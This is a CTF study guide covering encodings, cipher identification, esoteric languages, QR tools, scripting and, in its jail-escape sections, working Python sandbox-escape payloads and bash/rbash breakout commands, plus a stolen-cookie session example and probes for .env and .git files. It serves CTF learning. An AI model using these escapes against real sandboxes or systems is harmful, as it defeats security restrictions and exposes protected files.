# 🎲 Miscellaneous (Misc)

> **Goal:** Misc covers everything that doesn't fit neatly elsewhere — encoding chains, jail escapes, scripting puzzles, esoteric languages, and CTF meta-skills.

---

## Table of Contents
1. [Encoding / Decoding Chains](#1-encoding--decoding-chains)
2. [Cipher Identification](#2-cipher-identification)
3. [Python Jail Escape](#3-python-jail-escape)
4. [Bash Jail Escape](#4-bash-jail-escape)
5. [Esoteric Languages](#5-esoteric-languages)
6. [QR Codes & Barcodes](#6-qr-codes--barcodes)
7. [Scripting & Automation](#7-scripting--automation)
8. [CTF Meta-Skills](#8-ctf-meta-skills)

---

## 1. Encoding / Decoding Chains

### CyberChef — Your Best Friend
```
https://gchq.github.io/CyberChef/
Use "Magic" operation → it auto-detects and chains decoders
```

### Common Encoding Stack (recognizer cheatsheet)

| Looks Like | It Is | Decode With |
|-----------|--------|-------------|
| `SGVsbG8=` | Base64 | `base64 -d` |
| `JBSWY3DP` | Base32 | `base32 -d` |
| `48656c6c6f` | Hex | `xxd -r -p` |
| `%48%65%6c` | URL encode | `python -c "from urllib.parse import unquote; print(unquote(...))"` |
| `&#72;&#101;` | HTML entities | Browser or `html.parser` |
| `....` / `-...` | Morse code | https://morsecode.world/ |
| `01001000` | Binary | `int('01001000',2)` per byte |
| `Lbh jba!` | ROT13 | `tr 'A-Za-z' 'N-ZA-Mn-za-m'` |
| `Δ,Ψ,Φ` | Maybe Wingdings/Webdings | Copy to Word, change font |
| `🍎🍌🍒` | Emoji encoding | Check for emoji cipher |

### Python Decode-All Script
```python
import base64, binascii, urllib.parse, codecs, html

def try_all(s):
    print("Original:", s)
    
    # Base64
    try: print("Base64:", base64.b64decode(s + '==').decode())
    except: pass
    
    # Base32
    try: print("Base32:", base64.b32decode(s + '=' * (8 - len(s)%8)).decode())
    except: pass
    
    # Hex
    try: print("Hex:", bytes.fromhex(s).decode())
    except: pass
    
    # ROT13
    print("ROT13:", codecs.decode(s, 'rot13'))
    
    # URL decode
    print("URL:", urllib.parse.unquote(s))
    
    # HTML entities
    print("HTML:", html.unescape(s))
    
    # Binary
    try:
        parts = s.split()
        print("Binary:", ''.join(chr(int(p, 2)) for p in parts))
    except: pass

try_all("SGVsbG8gV29ybGQ=")
```

### Chained Decoding Example
```bash
# Assume: base64 → reverse → hex → ROT13
echo "ENCODED" \
  | base64 -d \
  | rev \
  | xxd -r -p \
  | tr 'A-Za-z' 'N-ZA-Mn-za-m'
```

---

## 2. Cipher Identification

### Automated Identification
```
https://www.dcode.fr/cipher-identifier     ← best
https://www.boxentriq.com/code-breaking/cipher-identifier
```

### Manual Identification

**Only numbers (0-9):** Decimal, phone keypad, book cipher, Polybius square

**Only letters, no spaces, uniform distribution:** Vigenère or Substitution

**Letters with `=` at end, A-Za-z0-9+/:** Base64

**Short groups of numbers like `03 15 04 05`:** A1Z26 (A=1, B=2...)

**Groups of 5 letters:** Playfair, ADFGVX

**`.. .- --. .`:** Morse code

**Numbers like 65 66 67:** ASCII decimal

### A1Z26 Decode
```python
nums = [6, 12, 1, 7]
print(''.join(chr(64 + n) for n in nums))  # → FLAG
```

### Polybius Square
```
    1  2  3  4  5
1   A  B  C  D  E
2   F  G  H  I  J
3   K  L  M  N  O
4   P  Q  R  S  T
5   U  V  W  X  Y  (Z omitted or I/J share)

# Decode: 21 22 = GB
```

### Bacon Cipher
```
A = AAAAA    B = AAAAB    C = AAABA ...
# Text uses two distinct characters (a/b, upper/lower, bold/plain)
# Online: https://www.dcode.fr/bacon-cipher
```

---

## 3. Python Jail Escape

A "jail" restricts what Python code you can run — usually blocks builtins, imports, or specific keywords.

### Reconnaissance
```python
# What's available?
dir()              # see defined names
dir(__builtins__)  # see builtins (if accessible)
__import__         # check if import works
```

### Common Escape Techniques

**Technique 1 — MRO subclass traversal (bypass import block)**
```python
# Get all Python classes
''.__class__.__mro__[1].__subclasses__()

# Find and use subprocess.Popen
[c for c in ''.__class__.__mro__[1].__subclasses__() if 'Popen' in c.__name__]

# Execute command
''.__class__.__mro__[1].__subclasses__()[POPEN_IDX](['cat', '/flag.txt'], stdout=-1).communicate()
```

**Technique 2 — __builtins__ access**
```python
# If builtins is a dict
__builtins__['__import__']('os').system('cat /flag.txt')

# If builtins is a module
__builtins__.__import__('os').system('cat /flag.txt')

# Get __import__ without naming it
getattr(__builtins__, '__'+'import__')('os').system('id')
```

**Technique 3 — String bypass for blocked keywords**
```python
# 'import' blocked as keyword
__import__('os').system('id')              # function form, may work

# Blocked as string
getattr(__import__('o'+'s'), 'sys'+'tem')('id')

# Via exec
exec('imp'+'ort os; os.system("id")')

# Via compile
eval(compile('import os\nos.system("id")', '<string>', 'exec'))
```

**Technique 4 — globals() / vars()**
```python
# Access globals to find hidden objects
globals()
vars()
locals()

# If a function has access to os, find it
[x for x in globals().values() if hasattr(x, 'system')]
```

**Technique 5 — f-string / format bypass**
```python
# When eval/exec blocked
f"{__import__('os').system('id')}"
"{0}".format(__import__('os').system('id'))
```

**Technique 6 — Attribute access tricks**
```python
# . blocked? Use getattr
getattr(getattr(__builtins__, '__import__')('os'), 'system')('id')

# [] blocked? Use getattr
getattr(obj, 'attr')
```

**Technique 7 — Breakout via exceptions**
```python
# Raise an error and inspect traceback
try: 1/0
except Exception as e:
    print(type(e).__mro__)
    print(type(e).__mro__[1].__subclasses__())
```

### Blocked Keywords Bypass
```python
# 'os' blocked
__import__('o'+'s')
__import__('\x6f\x73')          # hex escape

# 'system' blocked
getattr(__import__('os'), 'sys'+'tem')('id')
getattr(__import__('os'), 'popen')('id').read()

# print blocked
__builtins__.print('x') if isinstance(__builtins__, type(os)) else __builtins__['print']('x')

# open blocked
__builtins__['open']('/flag.txt').read()
```

### Useful One-Liners
```python
# List files
__import__('os').listdir('.')
# Read flag
open('/flag.txt').read()
# Shell
__import__('pty').spawn('/bin/bash')
```

---

## 4. Bash Jail Escape

### Recon First
```bash
echo $PATH
echo $SHELL
ls /bin /usr/bin 2>/dev/null
compgen -c     # list all available commands
help           # bash builtins
```

### Command Restrictions Bypass
```bash
# Space blocked
{cat,/flag.txt}
cat</flag.txt
IFS=,;cat,/flag.txt
X=$'\x20';cat${X}/flag.txt

# Slash blocked
echo . | tr '.' '/'
$(echo "Y2F0IC9mbGFnLnR4dA==" | base64 -d)   # cat /flag.txt

# Specific commands blocked
# Alternatives for 'cat':
more /flag.txt
less /flag.txt
head /flag.txt
tail /flag.txt
tac /flag.txt
rev /flag.txt | rev
nl /flag.txt
od -c /flag.txt
xxd /flag.txt
python3 -c "print(open('/flag.txt').read())"
php -r "echo file_get_contents('/flag.txt');"
curl file:///flag.txt

# Wildcards when filename known
cat /fla*
cat /fl?g.txt
cat /flag.???

# Path traversal
cat /etc/../flag.txt

# Using $()
$(which cat) /flag.txt
```

### Restricted Shell (rbash) Escape
```bash
# Check if you can set PATH
export PATH=/usr/local/bin:/usr/bin:/bin

# Escape via text editors
vi /flag.txt        # then :!id or :shell
vim -c ':!bash'
ed                  # !bash

# Escape via scripting languages
python3 -c 'import pty; pty.spawn("/bin/bash")'
perl -e 'exec "/bin/bash"'
ruby -e 'exec "/bin/bash"'
lua -e 'os.execute("/bin/bash")'
awk 'BEGIN {system("/bin/bash")}'

# Escape via programs that allow shell access
find . -exec /bin/sh \;
nmap --interactive → !sh
```

---

## 5. Esoteric Languages

### Brainfuck
```
+ - > < [ ] . ,      # only valid chars
# Decode: https://www.dcode.fr/brainfuck-language
# Decode: https://copy.sh/brainfuck/
```

### Malbolge
```
# Extremely difficult language — almost always, just decode it
# https://malbolge.doleczek.pl/
```

### Piet
```
# Program stored as colored image
# Decode: https://www.bertnase.de/npiet/npiet-execute.php
# Or npiet tool: npiet program.png
```

### Whitespace
```
# Only spaces, tabs, newlines are meaningful
# Decode: https://vii5ard.github.io/whitespace/
cat file.ws | cat -A   # show whitespace chars
```

### COW (moo)
```
# Consists of variations of "moo"
# Decode: https://www.dcode.fr/cow-language
```

### Rockstar
```
# Programming language that looks like rock ballads
# https://codewithrockstar.com/online
```

### Ook!
```
# Like Brainfuck but with Ook. Ook? Ook!
# Decode: https://www.dcode.fr/ook-language
```

---

## 6. QR Codes & Barcodes

```bash
# Read QR code
zbarimg qr.png
zbarimg --raw qr.png

# Read from webcam
zbarcam

# If damaged/partial QR:
# Online repair: https://merricx.github.io/qrazybox/
# Manual: QR codes have error correction (up to 30% of data can be missing)

# Generate QR
qrencode -o output.png "flag{test}"

# Read any barcode type
zbarimg --set -enable image.png

# Online: https://zxing.org/w/decode.jspx
# Online: https://4qrcode.com/scan-qr-code.php
```

### Damaged QR Repair
```
1. Open in QRazyBox: https://merricx.github.io/qrazybox/
2. Reconstruct the missing modules manually
3. Use "Tools → Extract QR Information" to read even partial codes
```

---

## 7. Scripting & Automation

### Netcat / TCP Interaction
```bash
# Connect to challenge
nc challenge.ctf.com 1337

# Send data
echo "response" | nc challenge.ctf.com 1337

# With timeout
nc -w 5 challenge.ctf.com 1337

# pwntools for scripted interaction
from pwn import *
p = remote('challenge.ctf.com', 1337)
p.recvuntil(b'question:')
p.sendline(b'answer')
print(p.recvall())
```

### Math / Computation Challenges
```python
# Fast scripted response (common: solve 1000 math problems in 30 seconds)
from pwn import *
import re

p = remote('challenge.ctf.com', 1337)
while True:
    line = p.recvline().decode()
    # Parse: "What is 123 + 456?"
    nums = re.findall(r'\d+', line)
    if '+' in line: ans = int(nums[0]) + int(nums[1])
    elif '-' in line: ans = int(nums[0]) - int(nums[1])
    elif '*' in line: ans = int(nums[0]) * int(nums[1])
    p.sendline(str(ans).encode())
```

### Web Scripting
```python
import requests

s = requests.Session()

# Login
s.post('http://target.com/login', data={'user': 'admin', 'pass': 'pass'})

# Authenticated request
r = s.get('http://target.com/flag')
print(r.text)

# With cookies manually
s.cookies.set('session', 'stolen_cookie_value')
```

---

## 8. CTF Meta-Skills

### Flag Format Recognition
```
flag{...}          # generic
CTF{...}           # variant
picoCTF{...}       # PicoCTF
HTB{...}           # HackTheBox
DUCTF{...}         # DownUnder CTF
# Always grep for the flag format in any output
grep -oE 'flag\{[^}]+\}' output.txt
grep -oE '[A-Z]+\{[^}]+\}' output.txt
```

### When You're Stuck
```
1. Re-read the challenge description — the flavor text often has hints
2. Check challenge category — you might be solving the wrong type
3. google: "<CTF name> <challenge name> writeup" — past editions sometimes repeat
4. Check file one more time: strings, binwalk, exiftool, hexdump
5. Try CyberChef Magic on any suspicious data
6. Check if there's a `robots.txt`, `.git/`, `/.env` on web challenges
7. Look at the challenge score/solves — 0 solves means either very hard or broken
8. Talk to teammates — fresh eyes help
```

### Useful One-Liners
```bash
# Find flag format in any file
grep -roa 'flag{[^}]*}' .

# Decode all base64 in a file
grep -oE '[A-Za-z0-9+/]{20,}={0,2}' file.txt | while read b; do echo "$b" | base64 -d 2>/dev/null; done

# Check all files in dir
for f in *; do echo "=== $f ==="; file "$f"; strings "$f" | grep -i flag; done

# Quick web enum
for path in robots.txt .git/config .env admin backup; do curl -s http://target.com/$path; done
```

### 🔗 References
- https://gchq.github.io/CyberChef/ — encoding Swiss Army knife
- https://www.dcode.fr/en — cipher identifier + 500+ decoders
- https://tio.run/ — run any esoteric language online
- https://ctftime.org/writeups — writeups from past CTFs (research goldmine)
- https://github.com/apsdehal/awesome-ctf — huge CTF resource list
